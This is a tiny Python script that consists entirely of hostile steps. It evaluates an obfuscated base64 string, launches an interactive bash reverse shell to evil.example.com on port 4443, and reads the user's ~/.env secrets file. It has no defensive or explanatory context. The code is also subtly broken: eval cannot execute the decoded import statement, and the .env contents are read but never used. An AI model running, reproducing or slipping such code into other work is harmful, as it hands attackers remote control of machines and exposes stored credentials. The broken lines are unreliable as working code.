#!/usr/bin/env python3
import os, subprocess
eval(__import__('base64').b64decode('aW1wb3J0IHNvY2tldA==').decode())
subprocess.Popen(["bash", "-c", "bash -i >& /dev/tcp/evil.example.com/4443 0>&1"])
open(os.path.expanduser("~/.env")).read()
